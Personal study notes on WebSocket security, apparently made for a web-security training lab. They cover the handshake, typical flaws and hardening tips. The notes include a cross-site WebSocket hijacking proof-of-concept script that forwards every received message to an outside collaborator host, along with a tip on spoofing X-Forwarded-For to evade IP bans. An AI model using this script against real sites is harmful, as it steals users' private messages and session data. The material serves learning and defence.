 ## What are WebSockets?
a connection between the server and the client , so they can send and receive  data without requesting it ,`Bi-directional`(Both can send data) & `Full Duplex` (both can send data at the same time).

## How are WebSocket connections established
Normally  client-side JavaScript
`var ws = new WebSocket("wss://normal-website.com/chat");`

X-Forwarded-For: 34.246.129.62

## Initiating 
- Start with  normal `Http` then upgrade the connection uses Http/s ports  with `ws://` for unencrypted and `wss://` for encrypted connection
- **101 status code**

**Web-socket handshake over HTTP.**

```http
GET /chat HTTP/1.1
Host: example.com
Upgrade: websocket
Connection: Upgrade
Sec-WebSocket-Key: dGhlIHNhbXBsZSBub25jZQ==
Sec-WebSocket-Version: 13
```
**Server response**
```http
HTTP/1.1 101 Switching Protocols 
Connection: Upgrade 
Upgrade: websocket 
Sec-WebSocket-Accept: 0FFP+2nmNIf/h+4BP36k9uzrYGk=
```
the connection remains open and can be used to send web-socket messages

#### Note

Several features of the WebSocket handshake messages are worth noting:

- The `Connection` and `Upgrade` headers  indicate  this is a WebSocket handshake.
- The `Sec-WebSocket-Version`  header specifies the version client is willing  to use.  typically `13`.
- The `Sec-WebSocket-Key`  header contains a Base64-encoded random value .
- The `Sec-WebSocket-Accept`  header contains a hash of the value submitted in the `Sec-WebSocket-Key`  header, concatenated with a specific string defined in the protocol specification. This is done to prevent misleading responses resulting from miss configured servers or caching proxies. 
## What  Messages  look

A simple message could be sent from the browser using client-side JavaScript like the following:
`ws.send("Peter Wiener");`
or 

`{"user":"Hal Pline","content":"I wanted to be a Playstation growing up, not a device to answer your inane questions"}`

### Most Vulne

- Injections ([[Bugs/scripts/Xss/XSS|XSS]] , sql injection ,command injections)
- [[IDOR]]
- Dos
- rate limits 
- Message Tampering / Privilege Escalation: editing message fields
  (`role`, `user`, `isAdmin`) client-side if server trusts them blindly.


### Manipulating WS connections
sometimes its necessary to manipulate teh WS handshake :
- Open more attack surface
- Some attacks cause the connection to drop 
- Tokens or other data in the original handshake request might be stale and need updating.

- mistrust in HTTP headers :  faking `X-Forwarded-For` Header to Bypass ip banned   
- session Handling flaws : `Cross-Site WebSocket Hijacking`
- Custom Headers : which can open new attacks surface
  
## Manipulating the WebSocket handshake to exploit vulnerabilities

here the WAF block the IP preventing handshake and connection process 
by using 

## cross-site WebSocket hijacking

 [[Bugs/Web/CSRF|CSRF]] can be used with websocket to known as **cross-site WebSocket hijacking attack `CSWSH`** 
  Its CSRF on the websocket handshake, it Depend solely on http cookie only  and no check for **`Origin`** . and `SameSite=Strict/Lax`
  
  **Different Between CSRF & CSWSH** :
  **Csrf** `Just Write`
  **CSWSH** `Read And Write`
  
## Risks
- **Perform unauthorized actions** `Sending sell request on Crypto-websocket coonnection`
- Retrieve sensitive data `Ai chat bot can access API key when asked `
  

```html
<script>  
    var ws = new WebSocket('wss://0a4c008e04b1d678820dbf0a00c10002.web-security-academy.net/chat');  
    ws.onopen = function() {  
        ws.send("READY");  
    };  
    ws.onmessage = function(event) {  
        fetch('https://075bda6rwxdibqttav404623vu1lpbd0.oastify.com', {method: 'POST', mode: 'no-cors', body: event.data});  
    };  
</script>
```

### HTTP Request Smuggling via WebSocket Upgrade

Send a malformed/unsupported WS Upgrade request → backend rejects it(non-101), 
but the proxy still thinks it upgraded and keeps the tunnel open → attacker smuggles HTTP requests through it, bypassing proxy
access controls.



### Extra Notes 
WebSocekt X AI
Most Ai chat uses Server send events(SSE) as its user send request the AI replies but for interactive connection 
1. Real-time voice  (ArrayBuffer / Blob) as Binary bytes 
2. AI Agents Collab 
3. some Custom APIs



## How to secure a WebSocket connection

- Use the `wss://` protocol (WebSockets over TLS).
- Hard code the URL of the WebSockets endpoint, and certainly don't incorporate user-controllable data into this URL.
- Protect the WebSocket handshake message against CSRF,
- Treat data received via the WebSocket as untrusted in both directions. 